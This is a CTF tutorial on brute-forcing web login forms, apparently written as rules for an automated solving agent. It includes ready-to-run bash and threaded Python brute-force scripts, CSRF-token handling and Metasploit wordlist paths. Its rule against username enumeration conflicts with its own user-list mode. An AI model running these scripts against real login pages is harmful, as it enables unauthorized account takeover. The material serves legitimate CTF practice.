# CTF Web - Login Form Brute-Force

## Login Form Brute-Force

CTF challenges often have weak or predictable credentials behind login forms. When no SQLi, NoSQLi, or cookie manipulation bypass is available, brute-force is the fallback — but only after narrowing the search space with intelligence from the challenge.

**When to brute-force:**
- Credentials are hinted at in source code comments, JS bundles, or HTML metadata
- The challenge provides password generation rules (e.g., "admin's password is his favorite color + birth year")
- Login has no rate limiting, no account lockout, and no CAPTCHA
- You've already extracted partial credentials from other bugs (e.g., username from IDOR, password format from `/proc` leak)

**Before brute-forcing, always:**
1. Check source code, JS files, robots.txt, and HTTP headers for credential hints
2. Try common CTF defaults manually: `admin:admin`, `admin:password`, `admin:flag`, `ctf:ctf`, `root:root`
3. Check if the registration endpoint leaks username validity (timing/enumeration)
4. Check if the login page leaks user existence via error message differences
5. **Username is ALWAYS `admin`, period.** Do NOT enumerate usernames. Do NOT create username lists. Even when the challenge says "common usernames" (常用用户名) or "weak passwords" (弱口令), the target account is still `admin` — those hints describe the PASSWORD, not the username. Only use a different username if the challenge gives a SPECIFIC different string (e.g., "username is root", "log in as testuser").
6. **NEVER create your own dictionary files.** Always use existing Kali wordlists directly from `/usr/share/wordlists/metasploit/`. The recommended password file is `burnett_top_1024.txt` (1,024 entries). Do NOT write `cat > passwords.txt << 'EOF' ...` — pipe the Kali file directly into your brute-force loop.
7. **Cap password dictionaries at 10,000 entries** — Kali metasploit dictionaries like `burnett_top_1024.txt` (1,024) and `unix_passwords.txt` (1,021) are already under this limit. Do NOT use `password.lst` (88k lines) without truncating.

### Dictionary Locations

**CRITICAL: Do NOT create dictionary files.** Never use `cat > passwords.txt << 'EOF'`, `echo > users.txt`, or `python3 -c '...' > /tmp/custom.txt`. Always pipe an existing Kali wordlist directly into your brute-force loop — do not make copies, do not write new files.

Use dictionaries in this order:

**1. Primary password file — use this for all standard login brute-force:**
```bash
/usr/share/wordlists/metasploit/burnett_top_1024.txt   # 1,024 common passwords
```

**2. Fallback password files (all under 10k entries):**
```bash
/usr/share/wordlists/metasploit/unix_passwords.txt      # 1,021 unix passwords
/usr/share/wordlists/metasploit/burnett_top_500.txt     # 500 common passwords
/usr/share/wordlists/metasploit/http_default_pass.txt   # 18 default passwords
```

**3. Combo files (username:password pairs, for Basic Auth or single-field forms):**
```bash
/usr/share/wordlists/metasploit/http_default_userpass.txt
/usr/share/wordlists/metasploit/tomcat_mgr_default_userpass.txt
```

**Example — pipe the wordlist directly, do NOT make a copy:**
```bash
while read pwd; do
  resp=$(curl -s -X POST http://target/login -d "username=admin&password=$pwd")
  if ! echo "$resp" | grep -q "login failed"; then
    echo "[+] Found: admin:$pwd"
    break
  fi
done < /usr/share/wordlists/metasploit/burnett_top_1024.txt
```

### Pre-Flight Recon

Before writing any brute-force script, send **one failed login** to understand the target. This determines the script's CONFIG values.

**Step 1 — Capture a failed login with browser DevTools:**
1. Open DevTools → Network tab, check "Preserve log"
2. Submit the login form with obviously wrong credentials (e.g., `test:wrongpassword`)
3. Find the POST request in the Network tab, note:
   - The exact URL (may differ from the form's `action` attribute)
   - The POST body field names (`username`/`user`/`email`/`login`, `password`/`pass`/`pwd`)
   - Any hidden fields (`csrf_token`, `nonce`, `timestamp`)
4. Right-click the request → "Copy as cURL" — this is your ground truth

**Step 2 — Determine the failure indicator:**
From the response body of the failed login, identify a string that **uniquely** marks failure:
- `"Invalid credentials"`, `"Wrong password"`, `"Login failed"`
- A CSS class: `"alert-danger"`, `"error-message"`
- HTTP status: some APIs return `401` on failure vs `200` on success

Set this as `FAIL_INDICATOR` in the script. If the response is identical regardless of credentials (no distinguishable failure text), leave `FAIL_INDICATOR = ""` — the script will print every attempt for manual triage.

**Step 3 — Quick probe script (optional):**

```python
#!/usr/bin/env python3
"""One-shot probe: send a wrong login and dump response details."""
import requests

TARGET = "http://target/login"
DATA   = {"username": "___wrong___", "password": "___wrong___"}
HEADERS = {
    "User-Agent": "Mozilla/5.0",
    "Content-Type": "application/x-www-form-urlencoded",
}

r = requests.post(TARGET, data=DATA, headers=HEADERS, allow_redirects=False, timeout=10)

print(f"Status: {r.status_code}")
print(f"Location: {r.headers.get('Location', 'none')}")
print(f"Content-Type: {r.headers.get('Content-Type', 'none')}")
# print first 500 chars of body to find a failure indicator
body = r.text[:500]
print(f"Body (first 500 chars):\n{body}")
```

Run this once, then fill in the CONFIG block of the brute-force script below with the field names and failure indicator you observed.

### Python Brute-Force Script

Three modes correspond to the three most common CTF login scenarios. All use `ThreadPoolExecutor` with the same dictionary priority from the section above. Adjust `TARGET_URL`, field names, and success detection per challenge.

#### Mode 1: Standard Form POST

Most common: HTML `<form>` POST with `application/x-www-form-urlencoded` body.
Edit the `>>> CONFIG <<<` block at the top of each script — target URL, dictionary paths, field names, and success detection.

**1a — Combo list (single file, `user:pass` per line):**

```python
#!/usr/bin/env python3
"""CTF login form brute-force — combo list mode.
1. Run Pre-Flight Recon first to get field names + failure indicator.
2. Edit the CONFIG block below, then:  python3 brute_login.py
"""
import requests
from concurrent.futures import ThreadPoolExecutor, as_completed

# >>> CONFIG — edit from pre-flight recon <<<
TARGET            = "http://target/login"
COMBO_FILE        = "/usr/share/wordlists/metasploit/http_default_userpass.txt"
USERNAME_FIELD    = "username"
PASSWORD_FIELD    = "password"
SUCCESS_INDICATOR = "Welcome"   # text ONLY on success (redirect, "Dashboard", "flag{")
FAIL_INDICATOR    = "Invalid"   # text on failed login; leave "" if unknown → prints all
THREADS           = 10
HEADERS = {
    "User-Agent": "Mozilla/5.0",
    "Content-Type": "application/x-www-form-urlencoded",
}
# >>> END CONFIG <<<

def try_login(username: str, password: str) -> tuple[str, str, bool]:
    session = requests.Session()
    data = {USERNAME_FIELD: username, PASSWORD_FIELD: password}
    try:
        r = session.post(TARGET, data=data, headers=HEADERS,
                         allow_redirects=False, timeout=10)
    except requests.RequestException:
        return (username, password, False)
    text = r.text
    if SUCCESS_INDICATOR and SUCCESS_INDICATOR in text:
        return (username, password, True)
    # alt: redirect away from login page
    # if r.status_code in (302, 303) and "login" not in r.headers.get("Location", ""):
    #     return (username, password, True)
    return (username, password, False)

with open(COMBO_FILE, "r", encoding="utf-8", errors="ignore") as f:
    combos = [l.strip() for l in f if ":" in l and not l.startswith("#")]

print(f"[*] {len(combos)} combos → {TARGET}")

with ThreadPoolExecutor(max_workers=THREADS) as pool:
    futures = {pool.submit(try_login, *c.split(":", 1)): c for c in combos}
    done = 0
    for f in as_completed(futures):
        u, p, ok = f.result()
        done += 1
        if ok:
            print(f"[+] {u}:{p}")
            pool.shutdown(wait=False, cancel_futures=True)
            break
        if FAIL_INDICATOR:
            if done % 100 == 0:
                print(f"  [{done}/{len(combos)}] ...")
        else:
            # no failure indicator → print every response for manual triage
            print(f"  [{done}] {u}:{p}")
    else:
        print("[-] None")
```

**1b — Separate user list + password list (cartesian product):**

```python
#!/usr/bin/env python3
"""CTF login brute-force — user × password cartesian mode.
1. Run Pre-Flight Recon first to get field names + failure indicator.
2. Edit the CONFIG block below, then:  python3 brute_login_users.py
"""
import requests
from concurrent.futures import ThreadPoolExecutor, as_completed

# >>> CONFIG — edit from pre-flight recon <<<
TARGET            = "http://target/login"
USER_FILE         = "/usr/share/wordlists/metasploit/http_default_users.txt"
PASS_FILE         = "/usr/share/wordlists/metasploit/http_default_pass.txt"
USERNAME_FIELD    = "username"
PASSWORD_FIELD    = "password"
SUCCESS_INDICATOR = "Welcome"
FAIL_INDICATOR    = "Invalid"   # leave "" if unknown → prints all
THREADS           = 10
HEADERS = {
    "User-Agent": "Mozilla/5.0",
    "Content-Type": "application/x-www-form-urlencoded",
}
# >>> END CONFIG <<<

def try_login(username: str, password: str) -> tuple[str, str, bool]:
    session = requests.Session()
    data = {USERNAME_FIELD: username, PASSWORD_FIELD: password}
    try:
        r = session.post(TARGET, data=data, headers=HEADERS,
                         allow_redirects=False, timeout=10)
    except requests.RequestException:
        return (username, password, False)
    if SUCCESS_INDICATOR and SUCCESS_INDICATOR in r.text:
        return (username, password, True)
    return (username, password, False)

def brute_user(username: str, passwords: list[str]) -> tuple[str, str | None]:
    for pwd in passwords:
        _, _, ok = try_login(username, pwd)
        if ok:
            return (username, pwd)
    return (username, None)

with open(USER_FILE, "r", encoding="utf-8", errors="ignore") as f:
    users = [l.strip() for l in f if l.strip() and not l.startswith("#")]
with open(PASS_FILE, "r", encoding="utf-8", errors="ignore") as f:
    passwords = [l.strip() for l in f if l.strip() and not l.startswith("#")]

total = len(users) * len(passwords)
print(f"[*] {len(users)}u × {len(passwords)}p = {total} attempts → {TARGET}")

with ThreadPoolExecutor(max_workers=THREADS) as pool:
    futures = {pool.submit(brute_user, u, passwords): u for u in users}
    done = 0
    for f in as_completed(futures):
        u, pwd = f.result()
        done += len(passwords)
        if pwd:
            print(f"[+] {u}:{pwd}")
            pool.shutdown(wait=False, cancel_futures=True)
            break
        if FAIL_INDICATOR:
            if done % 100 == 0:
                print(f"  [{done}/{total}] ...")
        else:
            print(f"  [{done}] tried user={u}")
    else:
        print("[-] None")
```

### CSRF Token Handling

Many login forms include a CSRF token field. The general approach:

```python
def get_csrf_token(session: requests.Session, login_page_url: str) -> tuple[str, str]:
    """Fetch login page, extract CSRF token. Returns (token_value, cookie_value)."""
    r = session.get(login_page_url, headers=HEADERS, timeout=10)
    # Parse the token from the form — adjust selector to match the challenge
    from html.parser import HTMLParser

    class CSRFExtractor(HTMLParser):
        def __init__(self):
            super().__init__()
            self.token = None
        def handle_starttag(self, tag, attrs):
            if tag == "input":
                attrs = dict(attrs)
                if attrs.get("name") in ("csrf_token", "_csrf", "csrfmiddlewaretoken",
                                          "authenticity_token", "__RequestVerificationToken"):
                    self.token = attrs.get("value")

    parser = CSRFExtractor()
    parser.feed(r.text)
    return (parser.token, r.cookies.get_dict())

# Usage in try_login():
# token, cookies = get_csrf_token(session, LOGIN_PAGE)
# data["csrf_token"] = token
# r = session.post(TARGET, data=data, headers=HEADERS, cookies=cookies, ...)
```

**Key insight:** CSRF tokens are per-session, not per-request — fetch once per `requests.Session()` rather than every attempt. If the token is per-request, use the same session and extract the token from each response for the next request.

### Non-Standard Login: JSON Body

For APIs that accept JSON login (increasingly common in CTFs):

```python
def try_login_json(username: str, password: str) -> tuple[str, str, bool]:
    session = requests.Session()
    payload = {"username": username, "password": password}
    r = session.post(TARGET, json=payload, headers=HEADERS, timeout=10)
    # JSON APIs typically return {"success": true} or {"error": "..."}
    try:
        resp = r.json()
        if resp.get("success") or "token" in resp:
            return (username, password, True)
    except Exception:
        pass
    return (username, password, False)
```

### Detection: When to Reach for Brute-Force

| Clue | Action |
|------|--------|
| No rate limiting (fast responses, no 429) | Brute-force directly |
| Error message says "wrong password" (not "user not found") | Valid username enumeration → narrow to password-only brute-force |
| Registration endpoint leaks username format | Generate candidate usernames |
| JS bundle contains `TODO: remove default password` | Try the context as password |
| Challenge description mentions "easy password" | Run top-100 passwords first |
| Login response time differs for valid vs invalid users | Username enumeration oracle first, then brute-force the valid one |
